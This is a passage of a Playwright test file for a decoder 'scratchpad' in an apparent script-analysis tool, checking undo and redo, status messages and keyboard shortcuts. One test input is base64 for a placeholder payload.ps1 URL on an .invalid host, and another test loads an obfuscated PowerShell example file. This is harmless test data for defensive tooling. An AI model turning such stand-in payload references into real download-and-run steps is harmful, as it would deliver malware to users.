      inp.dispatchEvent(new Event('input', { bubbles: true }));
      app._scratchUndo(s, false);
    });
    await settle(page);
    expect(await steps(page).nth(1).locator('.sp-param-text input').nth(1).inputValue()).toBe('F');
    expect(await stepText(page, 2)).toBe('Fed cba');
    expect(await stepText(page, 3)).toBe('fed cba');
    // Auto on a step, and that step's add undone while the decoders run.
    await openScratchpad(page);
    await page.evaluate(() => {
      const app = (window as any).app, s = app._scratchCurrent;
      app._scratchSetInput(s, { text: 'aHR0cDovL2EuZXhhbXBsZS5pbnZhbGlkL3gvcGF5bG9hZC5wczE=' });
    });
    await settle(page);
    await addStep(page, 'trim');
    await page.evaluate(() => {
      const app = (window as any).app, s = app._scratchCurrent;
      app._scratchAuto(s);
      app._scratchUndo(s, false);
    });
    await settle(page);
    expect(await steps(page).count()).toBe(0);
    await expect(page.locator('#scratch-root .sp-status-line')).toContainText('changed while the decoders ran');
  });

  test('a change the history cannot hold is made, and says it cannot be undone', async ({ page }) => {
    await threeSteps(page);
    await page.evaluate(() => {
      // @ts-ignore: a global of the page
      const R = ScratchRecipe;
      const orig = R.record;
      R.record = (h: any, ...rest: any[]) => { R.record = orig; h.past.length = 0; h.future.length = 0; h.bytes = 0; return { kept: false, joined: false, entry: null }; };
    });
    await steps(page).nth(1).locator('.sp-remove').click();
    await settle(page);
    expect(await steps(page).count()).toBe(2);
    await expect(page.locator('#scratch-root .sp-status-line')).toContainText('cannot be undone');
    await expect(page.locator('#scratch-root .sp-undo')).toBeDisabled();
  });

  // The byte budget's drops are met only with tens of MiB in the history
  // (scratch-history.test.js has them); here the engine's count is
  // stood in for, the entries it names really dropped, to see the view
  // say it.
  test('a change or a redo that makes the byte budget drop the oldest changes says how many went', async ({ page }) => {
    await threeSteps(page);
    const status = page.locator('#scratch-root .sp-status-line');
    const stub = (fn: string, n: number) => page.evaluate(([fn, n]) => {
      // @ts-ignore: a global of the page
      const R = ScratchRecipe;
      const orig = R[fn];
      R[fn] = (h: any, ...rest: any[]) => {
        R[fn] = orig;
        const res = orig(h, ...rest);
        for (let i = 0; i < n; i++) h.bytes -= h.past.shift().bytes;
        return Object.assign({}, res, { dropped: n });
      };
    }, [fn, n] as [string, number]);
    const past = () => page.evaluate(() => (window as any).app._scratchCurrent.hist.past.length);
    const n0 = await past();
    expect(n0).toBeGreaterThanOrEqual(4);
    await stub('record', 2);
    await steps(page).nth(1).locator('.sp-remove').click();
    await settle(page);
    await expect(status).toContainText('To keep this change (remove step 2');
    await expect(status).toContainText('the 2 oldest changes went: they can no longer be undone.');
    await expect(page.locator('#toast')).toContainText('the 2 oldest changes went');
    expect(await past()).toBe(n0 - 1);
    await page.locator('#scratch-root .sp-undo').click();
    await settle(page);
    await expect(status).toContainText('Undone: remove step 2');
    await expect(status).not.toContainText('oldest');
    await stub('redo', 1);
    await page.locator('#scratch-root .sp-redo').click();
    await settle(page);
    await expect(status).toContainText('Redone: remove step 2');
    await expect(status).toContainText('To keep it for undo, the oldest change went: it can no longer be undone.');
    expect(await steps(page).count()).toBe(2);
    expect(await past()).toBe(n0 - 2);
  });

  test('a burst of typing in one field is one entry', async ({ page }) => {
    await threeSteps(page);
    const find = steps(page).nth(1).locator('.sp-param-text input').nth(0);
    await find.click();
    await find.press('End');
    await find.pressSequentially(' ab');
    await settle(page);
    await steps(page).nth(1).focus();
    await page.keyboard.press('Control+z');
    await settle(page);
    expect(await find.inputValue()).toBe('f');
    expect(await stepText(page, 2)).toBe('Fed cba');
  });

  test('Ctrl+Z in a field that cannot be typed in is the recipe\'s; with nothing to do, undo and redo say so', async ({ page }) => {
    await openScratchpad(page);
    const status = page.locator('#scratch-root .sp-status-line');
    const hist = () => page.evaluate(() => { const h = (window as any).app._scratchCurrent.hist; return [h.past.length, h.future.length]; });
    // Nothing done yet: the keys say so in the status line, and do nothing.
    await page.locator('#scratch-root .sp-input-card').focus();
    await page.keyboard.press('Control+z');
    await expect(status).toContainText('Nothing to undo.');
    await page.keyboard.press('Control+y');
    await expect(status).toContainText('Nothing to redo.');
    await expect(status).not.toContainText('Nothing to undo.');
    expect(await hist()).toEqual([0, 0]);
    await page.evaluate(() => {
      const app = (window as any).app, s = app._scratchCurrent;
      app._scratchSetInput(s, { text: 'abc def' });
    });
    await settle(page);
    await addStep(page, 'reverse');
    await addStep(page, 'change case');
    // The next change takes the note away.
    await expect(status).not.toContainText('Nothing to');
    // Step 1 off: its output is read-only.
    const toggle = steps(page).nth(0).locator('.sp-toggle input');
    await toggle.uncheck();
    await settle(page);
    const out1 = steps(page).nth(0).locator('.sp-out textarea');
    await expect(out1).toHaveJSProperty('readOnly', true);
    const sel = steps(page).nth(1).locator('select');
    await expect(sel).toHaveCount(1);
    // In the read-only output, Ctrl+Z undoes the last change of the
    // recipe; on a select, Ctrl+Y redoes it.
    await out1.focus();
    await page.keyboard.press('Control+z');
    await settle(page);
    expect(await toggle.isChecked()).toBe(true);
    await expect(status).toContainText('Undone: ');
    await sel.focus();
    await page.keyboard.press('Control+y');
    await settle(page);
    expect(await toggle.isChecked()).toBe(false);
    await expect(status).toContainText('Redone: ');
    // The same with the Mac helper on: Cmd+Z, Cmd+Shift+Z.
    await page.evaluate(() => { (window as any).app._scratchIsMac = () => true; });
    await out1.focus();
    await page.keyboard.press('Meta+z');
    await settle(page);
    expect(await toggle.isChecked()).toBe(true);
    await sel.focus();
    await page.keyboard.press('Meta+Shift+z');
    await settle(page);
    expect(await toggle.isChecked()).toBe(false);
    // With nothing left to redo, on the select: said, nothing changed.
    const before = await hist();
    await sel.focus();
    await page.keyboard.press('Meta+Shift+z');
    await expect(status).toContainText('Nothing to redo.');
    expect(await hist()).toEqual(before);
    expect(await toggle.isChecked()).toBe(false);
    await page.evaluate(() => { (window as any).app._scratchIsMac = () => false; });
    // In an output that can be typed in, the key is still the field's.
    const out2 = steps(page).nth(1).locator('.sp-out textarea');
    await expect(out2).toHaveJSProperty('readOnly', false);
    await out2.focus();
    await page.keyboard.press('Control+z');
    await settle(page);
    await expect(out2).toBeFocused();
    expect(await hist()).toEqual(before);
    expect(await toggle.isChecked()).toBe(false);
  });

  test('a step brought back by undo has the height it was given: set by hand, or expanded', async ({ page }) => {
    await recipeOf(page, 3);
    const box = (n: number) => steps(page).nth(n).locator('.sp-out textarea');
    // A height set by hand on step 2 (the grip writes it inline; its
    // mouseup keeps it), step 3 expanded.
    await box(1).evaluate((el: HTMLElement) => {
      el.style.height = '277px';
      el.dispatchEvent(new MouseEvent('mouseup', { bubbles: true }));
    });
    await steps(page).nth(2).locator('.sp-expand').click();
    await settle(page);
    await expect(steps(page).nth(2).locator('.sp-expand')).toHaveAttribute('aria-pressed', 'true');
    expect(await box(2).evaluate((el: HTMLElement) => el.style.maxHeight)).toBe('none');
    // Both removed, then both brought back.
    await steps(page).nth(2).locator('.sp-remove').click();
    await settle(page);
    await steps(page).nth(1).locator('.sp-remove').click();
    await settle(page);
    expect(await steps(page).count()).toBe(1);
    const undo = page.locator('#scratch-root .sp-undo');
    await undo.click();
    await settle(page);
    await undo.click();
    await settle(page);
    expect(await cardMarks(page)).toEqual([0, -1, -1]);
    expect(await box(1).evaluate((el: HTMLElement) => el.style.height)).toBe('277px');
    await expect(steps(page).nth(2).locator('.sp-expand')).toHaveAttribute('aria-pressed', 'true');
    expect(await box(2).evaluate((el: HTMLElement) => el.style.maxHeight)).toBe('none');
    // And the expand button takes it back to the height that fits it.
    await steps(page).nth(2).locator('.sp-expand').click();
    await settle(page);
    await expect(steps(page).nth(2).locator('.sp-expand')).toHaveAttribute('aria-pressed', 'false');
    expect(await box(2).evaluate((el: HTMLElement) => el.style.maxHeight)).toBe('');
  });

  test('a change that changes nothing makes no entry: the field\'s own Ctrl+Z after an undo wrote it leaves redo', async ({ page }) => {
    await openScratchpad(page);
    await page.evaluate(() => { const app = (window as any).app; app._scratchSetInput(app._scratchCurrent, { text: 'hello world abcd' }); });
    await settle(page);
    await addStep(page, 'find and replace');
    const hist = () => page.evaluate(() => { const h = (window as any).app._scratchCurrent.hist; return [h.past.length, h.future.length]; });
    const find = steps(page).nth(0).locator('.sp-param-text input').first();
    await find.click();
    await page.keyboard.type('abc');
    await settle(page);
    await page.keyboard.press('Escape');
    // The recipe's undo writes the field.
    await page.keyboard.press('Control+z');
    await settle(page);
    expect(await find.inputValue()).toBe('');
    const [past, future] = await hist();
    expect(future).toBe(1);
    // Back in the field, its own undo: the browser fires `input` with the
    // value the field already has.
    await page.keyboard.press('Enter');
    await expect(find).toBeFocused();
    await page.keyboard.press('Control+z');
    await settle(page);
    expect(await find.inputValue()).toBe('');
    expect(await hist()).toEqual([past, future]);
    // A parameter's `input`, a select's and a toggle's `change` with the
    // value they have: nothing either.
    await page.evaluate(() => {
      const card = document.querySelectorAll('#scratch-root .sp-step')[0];
      card.querySelector('.sp-param-text input')!.dispatchEvent(new Event('input', { bubbles: true }));
      card.querySelectorAll('.sp-params input[type="checkbox"]').forEach(el => el.dispatchEvent(new Event('change', { bubbles: true })));
      card.querySelector('.sp-toggle input')!.dispatchEvent(new Event('change', { bubbles: true }));
    });
    await settle(page);
    expect(await hist()).toEqual([past, future]);
    // The same input again (a file loaded twice): nothing.
    await page.evaluate(() => { const app = (window as any).app; app._scratchSetInput(app._scratchCurrent, { text: 'hello world abcd' }); });
    await settle(page);
    expect(await hist()).toEqual([past, future]);
    // Redo is still there and brings the typing back.
    await page.keyboard.press('Escape');
    await page.keyboard.press('Control+y');
    await settle(page);
    expect(await find.inputValue()).toBe('abc');
  });

  test('while the scratchpad is shown, an undo key it does not take never undoes typing in its fields', async ({ page }) => {
    await openScratchpad(page);
    await page.evaluate(() => {
      const app = (window as any).app, s = app._scratchCurrent;
      app._scratchSetInput(s, { text: 'hello world' });
      app._scratchAddStep(s, 'replace', { find: 'o', with: '0' });
      app._scratchAddStep(s, 'case', { to: 'upper' });
    });
    await settle(page);
    const withF = steps(page).nth(0).locator('.sp-param-text input').nth(1);
    await withF.click();
    await page.keyboard.press('End');
    await page.keyboard.type('OO');
    const input = page.locator('#scratch-root .sp-input-card textarea');
    await input.click();
    await page.keyboard.press('End');
    await page.keyboard.type(' typed');
    await page.evaluate(() => (document.activeElement as HTMLElement).blur());
    await settle(page);
    const seen = () => page.evaluate(() => {
      const s = (window as any).app._scratchCurrent;
      return JSON.stringify([s.recipe.input.text, s.recipe.steps.map((x: any) => x.params), s.hist.past.length, s.hist.future.length,
        Array.from(document.querySelectorAll('#scratch-root textarea, #scratch-root .sp-param-text input'), el => (el as HTMLInputElement).value)]);
    });
    const before = await seen();
    expect(before).toContain('hello world typed');
    expect(before).toContain('0OO');
    // A listener after the scratchpad's sees whether the key was stopped.
    await page.evaluate(() => {
      (window as any).__stopped = [];
      window.addEventListener('keydown', (e) => { if ((e.ctrlKey || e.metaKey) && /^[yz]$/i.test(e.key)) (window as any).__stopped.push(e.defaultPrevented); });
    });
    const press = async (keys: string[]) => {
      for (const k of keys) await page.keyboard.press(k);
      await settle(page);
      return page.evaluate(() => (window as any).__stopped.splice(0));
    };
    const keys = ['Control+z', 'Control+z', 'Control+Shift+z', 'Control+y', 'Control+z'];
    // Focus on a page control outside the scratchpad.
    await page.evaluate(() => (document.getElementById('btn-open') as HTMLElement).focus());
    expect(await press(keys)).toEqual(keys.map(() => true));
    expect(await seen()).toBe(before);
    // Under the Settings dialog, focus on the body.
    await page.evaluate(() => { (window as any).app._openSettingsDialog('settings'); (document.activeElement as HTMLElement).blur(); });
    expect(await press(keys)).toEqual(keys.map(() => true));
    expect(await seen()).toBe(before);
    await page.evaluate(() => (window as any).app._closeSettingsDialog());
    // Under the Open menu.
    await page.click('#btn-open');
    expect(await press(keys)).toEqual(keys.map(() => true));
    expect(await seen()).toBe(before);
    await page.keyboard.press('Escape');
    // With the Mac helper on, Ctrl+Z on a card is not the scratchpad's.
    await page.evaluate(() => { (window as any).app._scratchIsMac = () => true; });
    await steps(page).nth(1).focus();
    expect(await press(keys)).toEqual(keys.map(() => true));
    expect(await seen()).toBe(before);
    await page.evaluate(() => { (window as any).app._scratchIsMac = () => false; });
    // A read-only field has no undo of its own: the browser's would undo
    // the typing behind it.
    await page.evaluate(() => {
      const ro = document.createElement('input');
      ro.id = 'outside-ro';
      ro.readOnly = true;
      ro.value = 'ro';
      document.body.appendChild(ro);
      ro.focus();
    });
    expect(await press(keys)).toEqual(keys.map(() => true));
    expect(await seen()).toBe(before);
    // In a text field outside the scratchpad, the key is that field's.
    await page.evaluate(() => {
      const box = document.createElement('input');
      box.id = 'outside-box';
      document.body.appendChild(box);
    });
    await page.locator('#outside-box').click();
    await page.keyboard.type('xyz');
    expect(await press(['Control+z'])).toEqual([false]);
    expect(await page.locator('#outside-box').inputValue()).not.toBe('xyz');
  });

  test('Esc in a field focuses its card and Enter goes back in; Enter on a card goes to its first field', async ({ page }) => {
    await threeSteps(page);
    const ta = steps(page).nth(2).locator('.sp-out textarea');
    await ta.click();
    await ta.evaluate((el: HTMLTextAreaElement) => el.setSelectionRange(2, 5));
    await page.keyboard.press('Escape');
    await expect(steps(page).nth(2)).toBeFocused();
    await page.keyboard.press('Enter');
    await expect(ta).toBeFocused();
    expect(await ta.evaluate((el: HTMLTextAreaElement) => [el.selectionStart, el.selectionEnd])).toEqual([2, 5]);
    // From a parameter field, and back to it.
    const repl = steps(page).nth(1).locator('.sp-param-text input').nth(1);
    await repl.focus();
    await page.keyboard.press('Escape');
    await expect(steps(page).nth(1)).toBeFocused();
    await page.keyboard.press('Enter');
    await expect(repl).toBeFocused();
    // Arrows on a card, then Enter: its first parameter.
    await page.keyboard.press('Escape');
    await page.keyboard.press('ArrowUp');
    await page.keyboard.press('ArrowDown');
    await expect(steps(page).nth(1)).toBeFocused();
    await page.keyboard.press('Enter');
    await expect(steps(page).nth(1).locator('.sp-param-text input').nth(0)).toBeFocused();
    // The input card: its text area.
    await page.keyboard.press('Escape');
    await page.keyboard.press('ArrowUp');
    await page.keyboard.press('ArrowUp');
    await expect(page.locator('#scratch-root .sp-input-card')).toBeFocused();
    await page.keyboard.press('Enter');
    await expect(page.locator('#scratch-root .sp-input-card textarea')).toBeFocused();
  });

  test('with the Mac helper forced on, Alt+N in a text field opens nothing and on a card opens the picker', async ({ page }) => {
    await threeSteps(page);
    await page.evaluate(() => { (window as any).app._scratchIsMac = () => true; });
    const ta = steps(page).nth(0).locator('.sp-out textarea');
    await ta.focus();
    for (const k of ['Alt+KeyN', 'Alt+KeyA', 'Alt+KeyO', 'Alt+KeyD']) {
      await page.keyboard.press(k);
      await settle(page);
      await expect(page.locator('#scratch-root .sp-picker')).toHaveCount(0);
      await expect(ta).toBeFocused();
    }
    // On a card: the picker; Cmd+Z undoes.
    await steps(page).nth(0).focus();
    await page.keyboard.press('Alt+KeyN');
    await expect(page.locator('#scratch-root .sp-picker')).toBeVisible();
    await page.keyboard.press('Escape');
    await expect(steps(page).nth(0)).toBeFocused();
    expect(await steps(page).count()).toBe(3);
    await page.keyboard.press('Meta+z');
    await settle(page);
    expect(await steps(page).count()).toBe(2);
    // Off on another platform: Alt+N in a field opens the picker.
    await page.evaluate(() => { (window as any).app._scratchIsMac = () => false; });
    await ta.focus();
    await page.keyboard.press('Alt+KeyN');
    await expect(page.locator('#scratch-root .sp-picker')).toBeVisible();
  });

  test('S leaves sidebarOpen alone; Alt+N works with focus on <body>; no key acts on a hidden scratchpad or under a dialog', async ({ page }) => {
    await threeSteps(page);
    await steps(page).nth(0).focus();
    const before = await page.evaluate(() => (window as any).app.sidebarOpen);
    await page.keyboard.press('s');
    expect(await page.evaluate(() => (window as any).app.sidebarOpen)).toBe(before);
    await page.evaluate(() => { (document.activeElement as HTMLElement).blur(); });
    expect(await page.evaluate(() => document.activeElement === document.body)).toBe(true);
    await page.keyboard.press('Alt+KeyN');
    await expect(page.locator('#scratch-root .sp-picker')).toBeVisible();
    await page.keyboard.press('Escape');
    await expect(page.locator('#scratch-root .sp-picker')).toHaveCount(0);
    // Under the page's Settings dialog: nothing.
    await page.evaluate(() => { (document.activeElement as HTMLElement).blur(); (window as any).app._openSettingsDialog('help'); (document.activeElement as HTMLElement).blur(); });
    await page.keyboard.press('Alt+KeyN');
    await expect(page.locator('#scratch-root .sp-picker')).toHaveCount(0);
    // The Help tab lists the scratchpad's keys.
    await expect(page.locator('#help-scratch-keys')).toBeVisible();
    await expect(page.locator('.help-keys-wide')).toContainText('Undo');
    await page.evaluate(() => (window as any).app._closeSettingsDialog());
    // Another workspace entry shown: the scratchpad's keys are off.
    await drop(page, 'examples/windows-scripts/ps-obfuscation.ps1');
    expect(await page.evaluate(() => !!(window as any).app._scratchCurrent)).toBe(false);
    await page.evaluate(() => { (document.activeElement as HTMLElement).blur(); });
    const n = await page.evaluate(() => (window as any).app.workspace.entries.find((e: any) => e.scratch).scratch.recipe.steps.length);
    await page.keyboard.press('Alt+Backspace');
    await page.keyboard.press('Control+z');
    await settle(page);
    expect(await page.evaluate(() => (window as any).app.workspace.entries.find((e: any) => e.scratch).scratch.recipe.steps.length)).toBe(n);
  });
});
